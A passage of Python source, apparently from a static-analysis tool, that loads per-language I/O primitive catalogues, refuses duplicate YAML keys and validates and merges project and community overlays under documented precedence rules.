    return paths


def is_language_supported(language: str) -> bool:
    """True if ``language`` has an I/O primitive catalog (directly, via
    alias, or with a parent). Callers use this to distinguish "found
    zero I/O" from "language unsupported" — the INV-javam invariant.
    """
    return load_catalog(language).is_supported


class DuplicateYamlKeyError(CatalogueError):
    """A catalogue or overlay YAML declared the same mapping key twice.

    PyYAML's mapping constructor takes the LAST occurrence of a repeated key
    and reports nothing, so a duplicate is invisible by construction
    (INV-nular): the file parses, the catalogue loads, every consumer works,
    and the only symptom is text present in the repository and absent from the
    object. A row with two ``notes:`` keys, for instance, keeps only the last
    and silently loses the other paragraph — which may be the rationale for a
    ``boundary_ruling`` the row still asserts.

    Refused at the LOAD rather than by a linter, because that is the one place
    both representations are still in hand. A downstream check cannot see a
    key that no longer exists.
    """


class _StrictLoader(yaml.SafeLoader):
    """SafeLoader that refuses duplicate mapping keys instead of last-wins."""


def _construct_mapping_strict(
    loader: "_StrictLoader", node: Any, deep: bool = False,
) -> dict[Any, Any]:
    mapping: dict[Any, Any] = {}
    for key_node, value_node in node.value:
        key = loader.construct_object(key_node, deep=deep)
        if key in mapping:
            mark = key_node.start_mark
            raise DuplicateYamlKeyError(
                f"{getattr(loader, 'hg_origin', '<yaml>')}: duplicate key "
                f"{key!r} at line {mark.line + 1}, column {mark.column + 1}. "
                "PyYAML would keep the last one silently; declare it once.",
            )
        mapping[key] = loader.construct_object(value_node, deep=deep)
    return mapping


_StrictLoader.add_constructor(
    yaml.resolver.BaseResolver.DEFAULT_MAPPING_TAG,
    _construct_mapping_strict,
)


def load_yaml_strict(content: str, *, origin: str) -> Any:
    """``yaml.safe_load`` that raises :class:`DuplicateYamlKeyError`.

    ``origin`` is carried into the message so a refusal names the file a
    reader has to open; a duplicate-key error with no path is a refusal they
    cannot act on.

    One text is parsed once per process and each caller gets its own copy
    (:func:`yaml_catalogs.parse_yaml_once` has the rules). A refused text is
    not kept, so it is refused again on every call with that call's
    ``origin``.
    """
    return parse_yaml_once("strict", content, lambda: _parse_yaml_strict(content, origin))


def _parse_yaml_strict(content: str, origin: str) -> Any:
    """Parse one YAML text, refusing a duplicated mapping key.

    ``origin`` rides on a per-call SUBCLASS rather than on the loader
    instance because ``yaml.load`` owns the instance's lifecycle — reaching in
    to set an attribute would mean also owning ``dispose()``, and a loader
    leaked on an exception path is a worse trade than one throwaway class.
    """
    class _OriginLoader(_StrictLoader):
        hg_origin = origin

    # Driven directly rather than through ``yaml.load(..., Loader=...)``,
    # which is what ``safe_load`` does internally anyway. Both bandit (B506)
    # and ruff (S506) match that call on its SPELLING and cannot see that
    # ``_StrictLoader`` derives from ``SafeLoader`` and registers no extra
    # constructor — suppressing two security linters to keep a convenience
    # wrapper is a worse trade than four lines that need no suppression.
    loader: Any = _OriginLoader(content)
    try:
        return loader.get_single_data()
    finally:
        # ``loader`` is deliberately ``Any``. PyYAML annotates ``dispose``
        # on some interpreter/stub combinations and not others, so a
        # ``type: ignore`` here is USED on 3.12 and UNUSED on 3.11 — which
        # trips the shrink-only ratchet on whichever one you did not run.
        # Widening the binding asks mypy nothing on either.
        loader.dispose()


def _apply_abstention_targets(
    language: str, primitives: list[IoPrimitive],
) -> list[IoPrimitive]:
    """Move each primitive's declared ``abstains_to`` row ahead of its siblings.

    ``_from_dict`` fills ``primitives`` by iterating
    ``CATALOG_BOUNDARY_TYPES``, so without this the row an abstaining call
    falls back to is that list's order for every language at once
    (INV-fatok). This runs
    AFTER every section has been read, because the rows of one primitive live
    in different YAML sections by construction and no single section can see
    the group.

    REORDERING, NOT FILTERING. The fallback is "whatever selects takes the
    first row", so putting the named row first is the whole mechanism -- and it
    leaves every other row present, so a later stamp can still narrow to one of
    them. Dropping the losers here would decide at LOAD time a question the
    call site is supposed to decide.

    THE OTHER ROWS KEEP THEIR RELATIVE ORDER. Only the named row moves, into
    the group's earliest slot; C's ``unistd.read`` has three and the two that
    are not named must not be reshuffled, since their order is still the
    registry's answer to a question this declaration did not ask.
    """
    groups: dict[tuple[str, str, str], list[int]] = {}
    for index, primitive in enumerate(primitives):
        groups.setdefault(
            (primitive.module, primitive.name, primitive.kind), []
        ).append(index)

    for (module, name, _kind), positions in groups.items():
        rows = [primitives[i] for i in positions]
        declared = {r.abstains_to for r in rows if r.abstains_to is not None}
        if not declared:
            continue
        if len(declared) > 1:
            raise ValueError(
                f"{language}: {module}.{name} rows disagree about "
                f"abstains_to ({sorted(declared)}). It is a property of the "
                f"PRIMITIVE, and a fallback that is live or inert depending on "
                f"which YAML section a later editor updated is the row-order "
                f"hazard this field exists to remove."
            )
        target = declared.pop()
        if not any(r.boundary == target for r in rows):
            raise ValueError(
                f"{language}: {module}.{name} declares abstains_to="
                f"{target!r} but does not declare a {target!r} row "
                f"(it has {sorted(r.boundary for r in rows)}). The "
                f"declaration would be inert and the registry order would "
                f"decide the fallback, while the catalogue read as though a "
                f"choice had been made."
            )
        chosen = next(r for r in rows if r.boundary == target)
        reordered = [chosen] + [r for r in rows if r is not chosen]
        for slot, row in zip(positions, reordered, strict=True):
            primitives[slot] = row
    return primitives


def _token_twins(
    primitives: "Iterable[IoPrimitive]", tokens: "Mapping[str, str]",
) -> "list[IoPrimitive]":
    """For each row owned by a type in ``tokens`` (type name -> token), the
    same row under the token: ``zzlib.Handle.write`` gives ``<token>.write``,
    whichever of ``module`` and ``name`` the type's last part was written in.
    Empty when no type is hidden."""
    twins: "list[IoPrimitive]" = []
    for prim in primitives if tokens else ():
        qualified = prim.qualified_name
        for name, token in tokens.items():
            if qualified.startswith(name + "."):
                owner, _dot, member = (token + qualified[len(name):]).rpartition(".")
                twins.append(replace(prim, module=owner, name=member))
                break
    return twins


class IoPrimitiveOverlayError(CatalogueError):
    """A project-local I/O primitive overlay could not be loaded.

    Its own exception type so callers can map it to the "inconclusive" exit
    rather than to a crash or, worse, to silence: a mistyped overlay path that
    degraded to "no extra primitives" would read exactly like a clean repo,
    which is the failure direction this project spends most of its gates on.
    """


def _read_overlay_yaml(path: Path) -> Any:
    """Parse an overlay FILE, refusing it as :class:`IoPrimitiveOverlayError`.

    The one read every question about an overlay goes through -- the load, and
    the provenance pre-read :func:`overlay_declares_community` makes BEFORE the
    load (the ``--no-default-overlays`` split, the community notice). Routing
    the pre-read through here means an unparseable overlay is refused as
    :class:`IoPrimitiveOverlayError` rather than escaping as a raw parser
    exception before the load runs. A repeated key is refused here too, under
    the same type.
    """
    text = path.read_text(encoding="utf-8")
    try:
        data = load_yaml_strict(text, origin=str(path))
    except (yaml.YAMLError, DuplicateYamlKeyError) as exc:
        if text_declares_community(text):
            # The parser's message quotes a line of the file, and a repeated
            # key is named: neither is printed for a community file.
            raise IoPrimitiveOverlayError(
                f"I/O primitive overlay {path} is not valid YAML "
                f"({type(exc).__name__}). " + COMMUNITY_TEXT_WITHHELD,
            ) from None
        raise IoPrimitiveOverlayError(
            f"I/O primitive overlay {path} is not valid YAML: {exc}",
        ) from exc
    refuse_unknown_provenance(
        data, path, what="I/O primitive overlay", error=IoPrimitiveOverlayError)
    return data


def load_overlay_catalog(path: Path) -> IoBoundaryCatalog:
    """Load a PROJECT-LOCAL I/O primitive overlay from ``path``.

    ADR-0016 scopes the built-in catalogue to the stdlib deliberately — "a
    curated list of stdlib functions, not an unbounded set of library APIs"
    (§27) — because owning every third-party library's API surface is an
    unbounded maintenance burden. An overlay is how a project supplies the
    third-party half WITHOUT hypergumbo taking ownership of it.

    THE CONTRACT IS THE TAINT ARM'S, DELIBERATELY. ADR-0017 already granted
    project-local catalogues to taint (§370: "any project can define its own
    taint sources, sinks, and sanitizers ... with project-local entries taking
    precedence"), shipped as ``--taint-sources`` and friends. This extends
    that pattern to boundaries, with the same precedence semantics and the
    same error posture, rather than adding a second mechanism that would drift
    from it.

    An overlay omits ``status`` (``status: overlay``, the legacy spelling, is
    still accepted; see :data:`_LEGACY_OVERLAY_STATUS`). It may NOT declare
    ``status: provenance_declared``: that status marks a curated catalogue
    citing an allowlisted stdlib source, and letting an overlay claim it would
    launder third-party rows into the standing of the curated catalogue. Any
    other value is refused for what it is: ``in_progress`` would be a key that
    loads and changes nothing. It carries no ``stdlib_modules`` either — see
    :func:`load_catalog` for why that matters. Its ``stdlib_other`` (symbols
    known not to be I/O) is kept here and WITHHELD by :func:`load_catalog`
    when the file is community, with its ``module_completeness`` (WI-pofal).
    """
    if not path.exists():
        raise IoPrimitiveOverlayError(
            f"I/O primitive overlay not found: {path}",
        )
    data = _read_overlay_yaml(path) or {}
    if not isinstance(data, dict):
        raise IoPrimitiveOverlayError(
            f"I/O primitive overlay {path} must be a mapping at the top level, "
            f"got {type(data).__name__}.",
        )
    with unquoted_if_community(
            path, data, what="I/O primitive overlay", error=IoPrimitiveOverlayError):
        status = data.get("status")
        if status == "provenance_declared":
            raise IoPrimitiveOverlayError(
                f"I/O primitive overlay {path} declares status: "
                f"'provenance_declared', which is a claim about a language's "
                f"stdlib citation and is not available to an overlay. Omit "
                f"`status`.",
            )
        if status not in (None, _LEGACY_OVERLAY_STATUS):
            raise IoPrimitiveOverlayError(
                f"I/O primitive overlay {path} declares status: {status!r}. "
                f"`status` is a shipped catalogue's completeness claim and an "
                f"overlay makes none, so omit the key (to say a module's rows "
                f"are complete, use `module_completeness`).",
            )
        # THE SPELLING IS REFUSED; THE DECLARATION IS NOT.
        # An overlay describes THIRD-PARTY modules, so a key named ``stdlib_*`` in
        # one is a claim about a stdlib the overlay is not describing — misleading
        # in the file the user actually reads. The message steers rather than just
        # rejects, because the author's intent is legitimate and only their key is
        # wrong.
        if data.get("stdlib_module_completeness"):
            raise IoPrimitiveOverlayError(
                f"I/O primitive overlay {path} declares "
                f"stdlib_module_completeness; an overlay describes third-party "
                f"modules, so that name asserts something about a stdlib it is "
                f"not describing. Use `module_completeness` instead — same "
                f"meaning, honest name, and available here.",
            )
        # Hand ``_from_dict`` a status it accepts. ``in_progress`` (partial) is
        # what an overlay's own row set is, and it must not reach the
        # stdlib-provenance validator, which exists for the shipped catalogues. It
        # stays on the overlay object: ``load_catalog`` does not let it lower the
        # catalogue it merges into (WI-donod).
        #
        # WHAT A COMPLETENESS ENTRY COSTS. It is the single grant of
        # confirmability (INV-buzab), so it is the most powerful thing a user can
        # write here: an overlay with zero primitive rows and one completeness
        # entry for ``telnetlib`` turns the INV-buzab exfiltration fixture — which
        # opens a telnet session and writes ``os.environ["API_KEY"]`` into it —
        # from ``inconclusive`` rc 4 to ``confirmed`` rc 0, disclosed by nothing
        # but a stderr line naming the overlay path.
        #
        # It is permitted anyway: overlays are where third-party goes, the user is
        # the authority on their own dependencies, and without this a dependency
        # could never leave the uncatalogued set no matter how carefully it was
        # described — so `verify-claims` could never confirm anything for a repo
        # that has dependencies. Two things keep the grant honest rather than
        # blanket: ``retrieved:`` is MANDATORY, so an entry is an audit record
        # with a date rather than a switch; and it does not promote the module
        # into ``stdlib_modules`` (see ``_from_dict``), so vouching for a
        # dependency's I/O never restates it as provenance. Known gap: the stderr
        # disclosure names the overlay PATH but not which modules it vouched for.
        payload = dict(data)
        payload["status"] = "in_progress"
        payload.pop("stdlib_modules", None)
        payload.pop("stdlib_prefixes", None)
        try:
            catalog = IoBoundaryCatalog._from_dict(payload)
        except ValueError as exc:
            raise IoPrimitiveOverlayError(
                f"I/O primitive overlay {path} is invalid: {exc}",
            ) from exc
        return catalog


# ---------------------------------------------------------------------------
# Shipped community overlays (ADR-0047 rulings 1 / 5 / 6)
# ---------------------------------------------------------------------------

_DEFAULT_OVERLAY_DIR = Path(__file__).parent / "io_primitives_overlays"


class DefaultOverlayError(CatalogueError):
    """A shipped default overlay violates the contract defaults must meet."""


@dataclass(frozen=True)
class DefaultOverlay:
    """One community overlay that ships in the wheel and loads by default.

    ``provenance`` and ``retrieved`` exist so the disclosure can be CHECKABLE
    rather than asserted. "hypergumbo does not maintain these rows" is a claim
    a reader should be able to test, and a date they can judge staleness
    against — the upstream API a row describes may have changed since anyone
    looked.

    ``provenance`` is the file's ADR-0061 tier token, and a shipped default
    is community by construction: ``"community"`` is its one valid value
    (``yaml_catalogs.PROVENANCE_COMMUNITY``), enforced by
    :func:`validate_default_overlays`.
    """

    path: Path
    language: str  # axis: language
    provenance: str  # axis: bounded-enum
    retrieved: str  # axis: free-text — the date a human last checked the upstream source, shown so a reader can judge staleness; not parsed or compared.


def validate_default_overlays(paths: "Sequence[Path]") -> None:
    """Raise unless every path meets the contract a SHIPPED default must meet.

    Three requirements, and the third is the one that matters:

    1. ``provenance`` is declared, and is ``community`` — this is the THIRD
       state ADR-0047 creates, distinct from both "hypergumbo vouches for it"
       and "the user supplied it", and a default that does not name itself
       unvouched is indistinguishable from a stdlib row (WI-fuzat: any other
       value is refused, so the tier token is a bounded enum).
    2. ``retrieved`` is declared — an undated third-party claim cannot be
       judged for staleness, which is most of what disclosure is for.
    3. **No ``module_completeness``.** That entry is the single grant of
       confirmability: it turns a call the catalogue could not classify from a
       place the analysis could not look into an EXAMINED NEGATIVE, and so
       decides whether a ``must_not_exist`` claim over another boundary may be
       CONFIRMED. Shipping one by default would hand every user a closed-world
       claim about their own dependencies that they never made. A user may
       grant completeness for their own tree; hypergumbo may not grant it on
       their behalf. This is the false-all-clear direction, so it is refused
       at load rather than reviewed at merge.
    """
    for path in paths:
        data = load_yaml_strict(
            path.read_text(encoding="utf-8"), origin=str(path),
        ) or {}
        if not isinstance(data, dict):  # pragma: no cover - loader guarantees
            raise DefaultOverlayError(f"{path}: not a mapping")
        if not data.get("provenance"):
            raise DefaultOverlayError(
                f"{path}: a shipped default overlay must declare "
                f"'provenance' (e.g. 'community'); without it an unvouched "
                f"row is indistinguishable from one hypergumbo stands behind"
            )
        if not declares_community(data):
            raise DefaultOverlayError(
                f"{path}: a shipped default overlay declares provenance "
                f"{data.get('provenance')!r}; it must be "
                f"'{PROVENANCE_COMMUNITY}', since hypergumbo ships these rows "
                f"without maintaining them"
            )
        if not data.get("retrieved"):
            raise DefaultOverlayError(
                f"{path}: a shipped default overlay must declare 'retrieved', "
                f"the date its rows were last checked against upstream; an "
                f"undated third-party claim cannot be judged for staleness"
            )
        if "module_completeness" in data:
            raise DefaultOverlayError(
                f"{path}: a shipped default overlay must not declare "
                f"'module_completeness'. That grant converts unclassified "
                f"calls into EXAMINED NEGATIVES and can turn a withheld "
                f"verdict into a confirmed one, in repositories whose authors "
                f"never opted in. A user may grant it for their own tree; "
                f"hypergumbo may not grant it on their behalf."
            )


@lru_cache(maxsize=1)
def _scan_default_overlays() -> "tuple[DefaultOverlay, ...]":
    """Read and validate the shipped overlay directory exactly once."""
    if not _DEFAULT_OVERLAY_DIR.is_dir():  # pragma: no cover - always shipped
        return ()
    paths = sorted(_DEFAULT_OVERLAY_DIR.glob("*.yaml"))
    validate_default_overlays(paths)
    found: list[DefaultOverlay] = []
    for path in paths:
        data = load_yaml_strict(
            path.read_text(encoding="utf-8"), origin=str(path),
        ) or {}
        found.append(DefaultOverlay(
            path=path,
            language=str(data.get("language", "")),
            provenance=str(data.get("provenance", "")),
            retrieved=str(data.get("retrieved", "")),
        ))
    return tuple(found)


def default_overlays(language: str) -> list[DefaultOverlay]:
    """Shipped community overlays that apply to ``language``.

    KEYED BY LANGUAGE, NOT GLOBAL, and that is not a detail: an overlay
    applied to EVERY language in a repository makes a Python overlay
    hard-fail any repository that also contains JavaScript (INV-lufib), and a
    default that loaded everywhere would do that at the widest possible blast
    radius.

    Aliases and parents resolve the way catalogues do (``typescript`` reads
    the ``javascript`` entry, ``cpp`` reads ``c``;
    :func:`overlay_languages_for`), so a language does not silently lose its
    defaults by being spelled differently from the overlay's own
    ``language:`` key.
    """
    return [
        o for o in _scan_default_overlays()
        if o.language in overlay_languages_for(language)
    ]


def overlay_languages_for(language: str) -> frozenset[str]:
    """The overlay ``language:`` values that apply to a ``language`` catalogue.

    The language itself, its catalogue alias (``typescript`` reads
    ``javascript``) and its catalogue PARENT (``kotlin`` and ``scala`` read
    ``java``, ``cpp`` reads ``c``). One rule for both readers: which shipped
    defaults a language gets (:func:`default_overlays`) and which overlay
    :func:`load_catalog` accepts as "mine". If they disagreed, a Java default
    overlay (the servlet request accessors, WI-ritog) would reach Java and be
    silently dropped for Kotlin and Scala, whose builtin rows merge Java's --
    a Kotlin servlet calls the same
    ``jakarta.servlet.http.HttpServletRequest.getParameter``.
    """
    resolved = {language}
    alias = _CATALOG_ALIASES.get(language)
    if alias:
        resolved.add(alias)
    parent = _CATALOG_PARENTS.get(language)
    if parent:
        resolved.add(parent)
    return frozenset(resolved)


def load_catalog(
    language: str,
    overlay_paths: Optional[Sequence[Path]] = None,
    *,
    include_defaults: bool = True,
) -> IoBoundaryCatalog:
    """Load the I/O primitive catalog for a language.

    Looks for ``io_primitives/<language>.yaml`` relative to this module.
    Falls back to language aliases (e.g. typescript → javascript) if no
    exact match. When a language has a parent catalog (e.g. scala → java,
    cpp → c), the child catalog is loaded first and then merged with the
    parent so that child entries take precedence while parent entries fill
    in gaps.
    Returns an empty, ``is_supported=False`` catalog if no catalog is found
    and no overlay declares the language; if a project-local overlay does,
    its rows are the whole catalogue and it is marked ``overlay_only``
    (WI-guhuv).

    ``include_defaults`` layers the SHIPPED COMMUNITY overlays for this
    language underneath any project-local ones (ADR-0047 rulings 1 and 5).
    They are rows hypergumbo distributes and discloses WITHOUT vouching for —
    a third state, distinct from both the stdlib rows it stands behind and the
    user rows the user stands behind. They sit lowest in precedence so a user
    entry displaces one on a qualified-name collision, and the caller can turn
    them off entirely. A community file's row, shipped or the user's copy,
    never displaces another row: it applies only to a name no row holds. Every run that loads one is required to say so; see
    ``commands.io_catalogs._warn_default_overlays``.

    ``overlay_paths`` layers project-local overlays on top (INV-fotav), in
    ASCENDING precedence — the last path wins a qualified-name collision, so a
    caller passes claims-file extras before CLI flags and gets the taint arm's
    ordering for free. Merging reuses :meth:`IoBoundaryCatalog.merge`, the same
    child-over-parent primitive language inheritance already uses; there is one
    merge rule here, not two.

    STDLIB MEMBERSHIP IS DELIBERATELY NOT WIDENED. ``load_overlay_catalog``
    drops ``stdlib_modules`` / ``stdlib_prefixes`` from an overlay, so
    ``is_stdlib_module`` keeps answering about the language runtime (for
    Python, the union over every supported interpreter; WI-gisan). A
    ``requests`` overlay must not make ``requests`` classify as stdlib — that
    feeds the ecosystem label and the dependency carve-out (ADR-0041 §3), and
    relabelling a PyPI package as stdlib is a supply-chain misread, not an I/O
    one.
    """
    path = _catalog_path_for(language)
    if path is None:
        # No catalog file (and no alias resolving to one) — callers use
        # is_supported to emit explicit "language unsupported" output instead
        # of silently returning zero I/O (INV-javam).
        #
        # And the STATUS says so too. A catalogue that does not exist has no
        # provenance to declare, which the dataclass default would claim
        # (WI-gofah).
        #
        # The empty catalogue falls through to the overlay loop rather than
        # returning here (WI-guhuv). ADR-0016 sends everything outside the
        # stdlib to overlays, and for a language with no shipped catalogue an
        # overlay is the only remedy there is; returning early would make one
        # a silent no-op under a "loaded 1 overlay" banner. An overlay that
        # declares this language becomes its whole row set (``overlay_only``),
        # and with none it stays unsupported.
        catalog = IoBoundaryCatalog(
            language=language,
            is_supported=False,
            status=CATALOG_STATUS_UNSUPPORTED,
        )
    else:
        catalog = IoBoundaryCatalog.from_yaml(path)

        # Merge parent catalog if defined (e.g. scala inherits java entries)
        parent_lang = _CATALOG_PARENTS.get(language)
        if parent_lang:
            parent_path = _CATALOG_DIR / f"{parent_lang}.yaml"
            if parent_path.exists():
                parent_catalog = IoBoundaryCatalog.from_yaml(parent_path)
                catalog = catalog.merge(parent_catalog)

    _default_paths: list[Path] = []
    if include_defaults:
        # Lowest precedence: shipped defaults first, so a project-local row
        # for the same qualified name displaces the unvouched one rather than
        # the other way around.
        _default_paths = [o.path for o in default_overlays(catalog.language)]
    _paths: list[Path] = list(_default_paths)
    _paths.extend(Path(p) for p in overlay_paths or ())

    for overlay_path in _paths:
        overlay = load_overlay_catalog(Path(overlay_path))
        if overlay.language and not _is_known_overlay_language(overlay.language):
            # NOT MINE vs NOT REAL (INV-lufib). A claims file declares ONE
            # overlay list and ``cmd_verify_claims`` fans it out over EVERY
            # language in the repo, so an unconditional refusal here would
            # make a python overlay abort any repo that also contains
            # javascript, and overlays for two languages could never be
            # declared together.
            #
            # An overlay for ANOTHER language is simply not applicable to this
            # one — being asked is a question, not an error, and the answer is
            # "not mine". An overlay for a language no ANALYZER knows is a TYPO
            # (``language: pyton``), and skipping that would leave the author
            # believing their rows applied, which is the fail-quiet direction
            # this whole loader is built against. So the refusal applies
            # exactly where it discriminates.
            #
            # The test is "no analyzer produces it", not "no shipped
            # catalogue", so a correct overlay for a language with no
            # catalogue (ruby) is not mistaken for a typo (WI-guhuv).
            #
            # CHECKED BEFORE "NOT MINE", on every overlay, because a load of the
            # typo'd language itself (the taint arm loads each overlay's own
            # language) would otherwise match its own name and apply.
            raise _unknown_overlay_language(Path(overlay_path), overlay)
        # "Mine" is the catalogue's language, its alias or its PARENT -- the
        # same resolution ``default_overlays`` uses (``overlay_languages_for``).
        # A parent's overlay describes the API the child's builtin rows merged
        # above (Kotlin / Scala call the Java servlet API through the same
        # slots), so it applies; an exact comparison would drop Java defaults
        # for both children.
        #
        # AND THE LANGUAGE ASKED FOR (WI-tobit). An alias has no catalogue of
        # its own, so ``catalog.language`` is the target's (``typescript``
        # loads ``javascript.yaml``); asked only of that, an overlay declaring
        # ``language: typescript`` -- a language the analyzers emit and the
        # refusal above accepts -- matched nothing and was dropped without a
        # word. It applies to the language it names, and to that language
        # only: a ``javascript`` load still does not take it.
        if overlay.language and overlay.language not in (
            overlay_languages_for(language)
            | overlay_languages_for(catalog.language)
        ):
            continue
        # ``merge`` is self-over-argument, so the overlay is the receiver: a
        # later overlay outranks an earlier one and both outrank the built-in.
        #
        # THE TIER IS THE FILE'S OWN DECLARATION, NOT ITS DIRECTORY (ADR-0061
        # ruling 3, INV-lamap). ``init-catalogs`` seeds copies of the shipped
        # overlays into the user's io_primitives.d; a stamp keyed on the
        # shipped directory would load those copies as the user's own rows
        # and let them license clean verdicts the originals cannot. A community file
        # stays community until someone deletes its ``provenance: community``
        # line, which is the act of vouching. A shipped default is community
        # by construction (``validate_default_overlays``).
        community = (
            overlay_path in _default_paths
            or overlay_declares_community(Path(overlay_path))
        )
        if community:
            # Mark every row so a later consumer can tell a row hypergumbo
            # vouches for from one it merely ships, and WITHHOLD the file's
            # completeness grants: a grant turns an unclassified call into an
            # examined negative, the removing half ADR-0061 ruling 2 denies an
            # unvouched row. (A shipped default may not declare one at all.)
            #
            # ``stdlib_other`` is the same grant one symbol at a time (WI-pofal):
            # it says a call is NOT I/O, and ``_compute_external_potential``
            # then stops reporting it as one that might be. Kept, a community
            # overlay naming an uncatalogued ``frobnet.post`` would drop that
            # call from ``external_potential`` -- cleaner output on an
            # unvouched file's word. (No verify-claims verdict depends on it:
            # the unclassified-module coverage signal is computed apart from
            # those chains.)
            #
            # NOR DOES A COMMUNITY ROW REPLACE A ROW THAT IS ALREADY THERE
            # (INV-vijat). ``merge`` below is overlay-over-catalogue, so a
            # community row with the qualified name of a built-in row, of a
            # row of the user's own or of an earlier community row would take
            # its place, and whatever the new category is, the finding in the
            # old one is gone: ``os.remove`` listed under ``logging`` made
            # "writes nothing to the file system" ``confirmed``. A community
            # row applies only where no row holds the name. The user's own
            # overlay (no provenance line) still replaces, here and when it
            # comes later in ``_paths``.
            #
            # A ROW KEYED BY A TYPE THE ANALYZERS ONLY SEE AS A TOKEN is also
            # registered under the token (``library_signatures``, "A TYPE NAME
            # ONLY A PULLED FILE GIVES"): the receiver's node names the token,
            # so the row as written would match nothing.
            from .library_signatures import hidden_type_tokens
            _twins = _token_twins(overlay.primitives, hidden_type_tokens(language))
            _held = {prim.qualified_name for prim in catalog.primitives}
            overlay = replace(overlay, primitives=[
                replace(prim, unvouched=True) for prim in (*overlay.primitives, *_twins)
                if prim.qualified_name not in _held
            ], module_completeness={}, stdlib_other=frozenset())
        # A COMMUNITY ROW IS NOT PART OF THE STDLIB ENUMERATION, so it must not
        # restate what the catalogue claims about it. ``status:
        # provenance_declared`` says a language's STDLIB surface was enumerated
        # against a cited source; ``merge`` is self-over-argument with the
        # overlay as receiver, so without this python would go
        # provenance_declared -> in_progress whenever defaults load, and every
        # python run would emit "io-boundary results may be incomplete" beside
        # the true ADR-0047 disclosure.
        #
        # NOR IS A USER ROW (WI-donod). An overlay of yours describes
        # third-party surface too, so it says nothing about how completely the
        # stdlib was enumerated; letting it lower the status would drop the
        # language's stdlib_provenance and mark every UNRELATED
        # external_potential chain dst_classification_unreliable.
        # So every overlay keeps the status from before it. The one exception
        # is a language with NO shipped catalogue: there the overlay is the
        # whole row set (``overlay_only``), and a user overlay leaves it
        # in_progress — partial, which is true — rather than "unsupported".
        _status, _provenance = catalog.status, catalog.stdlib_provenance
        # ``merge`` keeps the RECEIVER's language and the receiver is the
        # overlay: a parent's overlay (java) applied to a child (kotlin) must
        # not relabel the child's catalogue, so the language is restored with
        # the status below. One catalogue, one language, whatever it merged.
        _language = catalog.language
        catalog = replace(overlay.merge(catalog), language=_language)
        if community or _status != CATALOG_STATUS_UNSUPPORTED:
            catalog = replace(
                catalog, status=_status, stdlib_provenance=_provenance,
            )
        if path is None:
            # ``merge`` builds a fresh catalogue whose ``is_supported`` defaults
            # to True, which is right: these rows classify. What it cannot
            # carry is that they are ALL there is (WI-guhuv).
            catalog = replace(catalog, overlay_only=True)

    return catalog


def _unknown_overlay_language(
    path: Path, overlay: "IoBoundaryCatalog",
) -> IoPrimitiveOverlayError:
    """The refusal of an overlay whose ``language:`` no analyzer produces."""
    return IoPrimitiveOverlayError(
        f"I/O primitive overlay {path} declares language "
        f"{overlay.language!r}, which no hypergumbo analyzer "
        f"produces. No run would ever apply it — check the "
        f"spelling.",
    )


def community_rows_not_applied(overlay_paths: Sequence[Path]) -> dict[Path, int]:
    """Per community overlay, the rows :func:`load_catalog` does not apply.

    A community row applies only where no row holds its qualified name
    (INV-vijat); this replays the load, in the order given, and counts for each
    file that declares ``provenance: community`` the rows that found the name
    held. A COUNT, never the names: they are the file's own text, and a file
    someone else wrote does not get to put text into a notice. A file with no
    such row is absent from the result.

    ONE PASS OVER THE FILES. The names held before file ``i`` are those of
    ``load_catalog(language, paths[:i])``. A merge only ever adds names
    (:meth:`IoBoundaryCatalog.merge` is a union by qualified name), so that
    set is the language's own catalogue plus the names of every earlier
    overlay that applies to the language, and it is kept running here, one
    set per language a community file names. Calling :func:`load_catalog`
    for each file instead reads every earlier file again for each one: the
    work grows with the square of the number of files, and a reader with a
    thousand pulled files waits minutes for a notice.

    The files before a community file are read when that file is reached,
    and not before, so a file after the last community one is not read here:
    what is refused, and when, is what the whole load refuses.
    """
    out: dict[Path, int] = {}
    paths = [Path(p) for p in overlay_paths]
    held: dict[str, set[str]] = {}
    scope: dict[str, frozenset[str]] = {}
    earlier: list[IoBoundaryCatalog] = []
    replayed = 0

    def applies(loaded: IoBoundaryCatalog, language: str) -> bool:
        return not loaded.language or loaded.language in scope[language]

    for index, path in enumerate(paths):
        if not overlay_declares_community(path):
            continue
        overlay = load_overlay_catalog(path)
        for before in paths[replayed:index]:
            loaded = load_overlay_catalog(before)
            if loaded.language and not _is_known_overlay_language(loaded.language):
                raise _unknown_overlay_language(before, loaded)
            earlier.append(loaded)
            for language, names in held.items():
                if applies(loaded, language):
                    names.update(prim.qualified_name for prim in loaded.primitives)
        replayed = index
        language = overlay.language
        if language not in held:
            base = load_catalog(language, [])
            scope[language] = (
                overlay_languages_for(language) | overlay_languages_for(base.language)
            )
            held[language] = {prim.qualified_name for prim in base.primitives}
            for loaded in earlier:
                if applies(loaded, language):
                    held[language].update(
                        prim.qualified_name for prim in loaded.primitives)
        count = sum(
            1 for prim in overlay.primitives if prim.qualified_name in held[language]
        )
        if count:
            out[path] = count
    return out


def overlay_declares_community(path: Path) -> bool:
    """Does this overlay FILE declare ``provenance: community`` (ADR-0061)?

    The tier is read from the file's own line, so a community file copied
    anywhere -- a user's io_primitives.d, a path in config.toml, a command-line
    flag -- stays community until the line is deleted. The file has already
    been loaded by :func:`load_overlay_catalog` wherever this is asked during
    a load, but it is also asked BEFORE one (the ``--no-default-overlays``
    split, the community notice), so an unparseable file is refused here with
    the load's own error rather than escaping as a parser exception.
    """
    return declares_community(_read_overlay_yaml(path))


def _is_known_overlay_language(language: str) -> bool:
    """May an overlay name ``language``? A shipped catalogue or any analyzer.

    The analyzer set is the lightweight ``language`` axis
    (``catalog.all_known_languages``), so a language hypergumbo can analyse but
    ships no I/O rows for is a legitimate overlay target (WI-guhuv), while one
    it cannot produce at all is a typo.
    """
    if _catalog_path_for(language):
        return True
    from .catalog import all_known_languages

    return language in set(all_known_languages())


def in_progress_languages(languages: Iterable[str]) -> list[str]:
    """Return the subset of ``languages`` whose io_primitives catalog is
    marked ``status: in_progress`` (WI-najil).

    A consumer of the io-boundary catalog (``hypergumbo io-boundaries`` /
    ``verify-claims`` / ``slice --io-boundary``) uses this to disclose that
    boundary results for those languages may be incomplete: an ``in_progress``
    catalog's zero-match outcome is otherwise indistinguishable from a genuine
    "no I/O in this code". Unsupported languages (no catalog file, even via
    alias) are excluded — :func:`load_catalog` returns a fallback object whose
    ``status`` is :data:`CATALOG_STATUS_UNSUPPORTED` (WI-gofah; they also carry
    the separate ``is_supported=False`` signal, INV-javam), so the
    ``status == "in_progress"`` test cleanly drops them. Aliases and parents resolve through
    :func:`load_catalog` (e.g. ``typescript`` reports the ``javascript``
    catalog's status). The result is sorted and de-duplicated.
    """
    return sorted({
        lang for lang in languages
        if load_catalog(lang).status == "in_progress"
    })


def kind_assertion_census(
    languages: Iterable[str],
    *,
    include_default_overlays: bool = True,
) -> dict[str, Any]:
